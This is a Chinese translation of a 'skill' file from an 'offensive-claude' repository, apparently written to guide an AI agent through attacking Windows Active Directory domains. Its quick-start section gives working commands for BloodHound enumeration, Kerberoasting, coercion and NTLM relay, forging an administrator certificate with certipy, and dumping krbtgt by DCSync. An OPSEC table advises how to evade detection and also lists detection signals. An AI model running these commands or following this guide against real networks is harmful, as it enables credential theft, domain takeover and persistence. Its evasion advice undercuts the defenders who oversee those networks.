---
name: active-directory-attack
title: Active Directory 攻击
description: 在攻击 Windows Active Directory 域时使用——Kerberos roasting/委派、强制认证 + NTLM/Kerberos relay（CVE-2025-33073）、ADCS ESC1-16（EKUwu）、票据伪造与 DCSync、dMSA BadSuccessor（CVE-2025-53779）、BloodHound 攻击路径枚举、域控统治
platforms: [all]
severity_hint: 按实际影响评估
tags: [offensive-claude, active-directory-attack]
source: https://github.com/hypnguyen1209/offensive-claude/blob/main/skills/active-directory-attack/SKILL.md
license: MIT
author: hypnguyen1209
---

# Active Directory 攻击

## 何时启用

- 在获得任何域内立足点（凭据、hash 或未认证的网络位置）后攻击 Windows 域环境
- Kerberos 利用：Kerberoasting、AS-REP roasting、委派（RBCD/约束/非约束）、票据伪造
- 强制认证 + NTLM/Kerberos relay 链（PetitPotam/DFSCoerce → LDAP/ADCS、NTLM 反射 CVE-2025-33073）
- ADCS 证书模板滥用（ESC1-ESC16）与基于证书的域接管
- Windows Server 2025 域上的 dMSA / BadSuccessor 提权
- BloodHound CE 攻击路径发现、横向移动、DCSync 与域控统治持久化

## 技术映射表

| 技术 | ATT&CK | CWE | 参考 | 脚本 |
|-----------|--------|-----|-----------|--------|
| BloodHound CE / SharpHound 枚举 | T1482 | CWE-732 | references/bloodhound-enum-lateral.md | scripts/ad_recon.py |
| 密码喷洒 / PtH / PtT 横向移动 | T1550.002, T1550.003 | CWE-522 | references/bloodhound-enum-lateral.md | scripts/ad_recon.py |
| LAPS / gMSA 密码读取 | T1003 | CWE-522 | references/bloodhound-enum-lateral.md | scripts/ad_recon.py |
| Kerberoasting | T1558.003 | CWE-261 | references/kerberos-roasting-delegation.md | scripts/kerberoast_audit.py |
| AS-REP roasting | T1558.004 | CWE-308 | references/kerberos-roasting-delegation.md | scripts/kerberoast_audit.py |
| 基于资源的约束委派（RBCD） | T1558, T1098 | CWE-269 | references/kerberos-roasting-delegation.md | scripts/rbcd_takeover.py |
| 约束/非约束委派（S4U） | T1558 | CWE-269 | references/kerberos-roasting-delegation.md | scripts/rbcd_takeover.py |
| 强制认证（PetitPotam/DFSCoerce/PrinterBug/WebDAV） | T1187 | CWE-294 | references/coercion-relay.md | scripts/coerce_relay_chain.sh |
| NTLM relay（SMB/LDAP/ADCS） | T1557.001 | CWE-294 | references/coercion-relay.md | scripts/coerce_relay_chain.sh |
| NTLM 反射（CVE-2025-33073） | T1187, T1557.001 | CWE-294 | references/coercion-relay.md | scripts/coerce_relay_chain.sh |
| Kerberos relay / DNS CNAME（CVE-2026-20929） | T1557 | CWE-294 | references/coercion-relay.md | scripts/coerce_relay_chain.sh |
| ADCS ESC1（SAN）/ ESC15 EKUwu（CVE-2024-49019） | T1649 | CWE-295 | references/adcs-abuse.md | scripts/adcs_esc_finder.py |
| ADCS ESC8 relay / ESC16 CA 全域覆盖 | T1649, T1557.001 | CWE-295 | references/adcs-abuse.md | scripts/adcs_esc_finder.py |
| Golden / Silver / Diamond / Sapphire 票据 | T1558.001, T1558.002 | CWE-345 | references/ticket-forgery-dcsync.md | - |
| DCSync（DRSUAPI 复制） | T1003.006 | CWE-269 | references/ticket-forgery-dcsync.md | - |
| noPac / sAMAccountName 欺骗（CVE-2021-42278/87） | T1558 | CWE-287 | references/ticket-forgery-dcsync.md | - |
| dMSA BadSuccessor（CVE-2025-53779） | T1098, T1558 | CWE-269 | references/dmsa-badsuccessor.md | scripts/Get-BadSuccessorOUPermissions.ps1 |

## 快速开始

```bash
# 0. 将时钟与 DC 同步（Kerberos 需要 +/-5 分钟）
sudo ntpdate <DC_IP>   # 或：faketime "$(net time -S <DC>)" <cmd>

# 1. 枚举：BloodHound CE 采集（Linux）+ 掌握图谱
bloodhound-python -u user -p 'Pass' -d corp.local -dc dc01.corp.local -ns <DC_IP> -c all --zip
#   （使用 bloodhound-ce 分支；旧版采集器会破坏 CE 摄取）
nxc ldap <DC_IP> -u user -p 'Pass' --bloodhound --collection All --dns-server <DC_IP>

# 2. 图谱上的低成本收获：roast 所有可见对象
python3 scripts/kerberoast_audit.py -d corp.local --dc-ip <DC_IP> -u user -p 'Pass' --asrep --kerberoast

# 3. 若签名/EPA 较弱，强制认证 + relay 到 LDAP/ADCS（RBCD 或证书）
bash scripts/coerce_relay_chain.sh corp.local user 'Pass' <DC_IP> <RELAY_IP> ldap

# 4. ADCS 路径：查找 ESC1-16 并获取 DA 证书
python3 scripts/adcs_esc_finder.py -d corp.local -u user -p 'Pass' --dc-ip <DC_IP>
certipy req -u user@corp.local -p 'Pass' -ca CA -template Vuln -upn administrator@corp.local
certipy auth -pfx administrator.pfx -dc-ip <DC_IP>          # -> NT hash / TGT

# 5. 是否存在 Windows Server 2025？检查 BadSuccessor 暴露面
powershell -ep bypass -File scripts/Get-BadSuccessorOUPermissions.ps1

# 6. 域控统治：DCSync krbtgt -> Golden ticket / 持久化
impacket-secretsdump -just-dc-user 'corp\krbtgt' corp.local/da:'Pass'@<DC_IP>
```

## OPSEC 与检测（摘要）

| 技术 | 遥测 / IOC | 检测（Sigma / EDR） | OPSEC 说明 |
|-----------|-----------------|--------------------------|------------|
| SharpHound/LDAP 枚举 | 单台主机发出数百次 LDAP 查询；4662 目录访问 | SIEM 规则：单一来源 > N 次 LDAP 查询/分钟；ADWS 9389 峰值 | 使用 `--throttle/--jitter` 限速；优先 ADWS（SOAPHound）以躲避 LDAP 启发式检测 |
| Kerberoasting | 单台主机为大量 SPN 发出 RC4（0x17）的 4769 TGS-REQ | Sigma `win_security_susp_kerberos_manipulation`；对 RC4 TGS 突发告警 | 少量请求仅 AES 的 SPN；`/rc4opsec`；roast 少量账户，放慢速度 |
| AS-REP roasting | 4768 AS-REQ 无预认证；etype 23 | 对 DONT_REQ_PREAUTH 账户的 AS-REQ 告警 | 只针对 BloodHound 标记的账户；离线破解 |
| 强制认证 | EFSRPC/DFSNM/RPRN 命名管道调用；服务器向异常主机发起认证 | Sigma `coercion`/`PetitPotam`；RPC 防火墙（RpcFilter）日志 | 强制认证是“设计使然”；2025/24H2 移除 NTLM 会迫使回退到 Kerberos |
| NTLM relay / 反射 | 4624/4648 向自身发起 NTLM 登录；非服务器发起的 SMB→LDAP | 检测 SMB-signing:False 目标；CVE-2025-33073 DNS marshalled 记录 | 需要 signing:False 目标；补丁（2025 年 6 月）可检测 marshalled DNS 结构 |
| ADCS ESC | 4886/4887 证书签发；带任意 SAN/UPN 的证书；Web 模板上的 client-auth EKU | Sigma ADCS 签发异常；certutil 监控；ESC15 EKU 注入 | 恢复模板（ESC4）；certsrv 上启用 EPA 可阻断 ESC8 relay |
| 票据伪造 | TGT 生命周期异常；未经校验的 PAC；针对 krbtgt SPN 的 4769 | Golden：票据生命周期 > 策略；Sapphire 模仿真实 PAC（困难） | 匹配域票据策略的生命周期；使用 AES 密钥而非 RC4 |
| DCSync | 非 DC 发出 4662 DRSUAPI GetNCChanges | Sigma `dcsync`；对非 DC IP 的 DRSUAPI 复制告警 | 从看起来像 DC 的主机运行；避免 `/all`，只针对 krbtgt |
| dMSA BadSuccessor | 5137 dMSA 创建；5136 写入 msDS-ManagedAccountPrecededByLink | Sigma SharpSuccessor 执行；对 dMSA 属性设置 SACL（默认关闭！） | 已修补（2025 年 8 月）需同时控制两端；仍是凭据转储原语 |

## 深入阅读

- **references/bloodhound-enum-lateral.md** —— BloodHound CE v8 / OpenGraph、SharpHound CE 与 bloodhound-ce 采集器、NetExec、高价值 Cypher、密码喷洒、PtH/PtT/OverPtH、LAPS v1/v2 + gMSA 读取、AdminSDHolder/DSRM/Skeleton-Key 持久化。
- **references/kerberos-roasting-delegation.md** —— Kerberoasting（含定向/GenericWrite）、AS-REP roasting、RBCD、约束/非约束委派、S4U2self/S4U2proxy 滥用、tgt::deleg、hashcat 模式。
- **references/coercion-relay.md** —— 全部五种强制认证方法 + WebDAV/efsr_spray、向 SMB/LDAP/ADCS 的 NTLM relay、NTLM 反射（CVE-2025-33073）、Kerberos relay 与 DNS CNAME（CVE-2026-20929）、shadow-credential relay。
- **references/adcs-abuse.md** —— ESC1-ESC16 目录（含 Certipy v5）、EKUwu/ESC15（CVE-2024-49019）、ESC16 CA 全域覆盖、ESC8 relay、ESC9/ESC10 映射绕过、证书持久化。
- **references/ticket-forgery-dcsync.md** —— Golden/Silver/Diamond/Sapphire 票据、DCSync、noPac（CVE-2021-42278/87）、PAC 校验强制（CVE-2024-26248/29056）、信任/SID-history 与跨林。
- **references/dmsa-badsuccessor.md** —— dMSA 迁移内部机制、BadSuccessor（CVE-2025-53779）、补丁前后行为、SharpSuccessor / bloodyAD / NetExec 工具、检测。

---

> 来源：[offensive-claude](https://github.com/hypnguyen1209/offensive-claude/blob/main/skills/active-directory-attack/SKILL.md)
> 作者：hypnguyen1209；许可证：MIT
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
> 上游 references/scripts 未随本技能导入；需要时请查看 source 中的同目录文件。
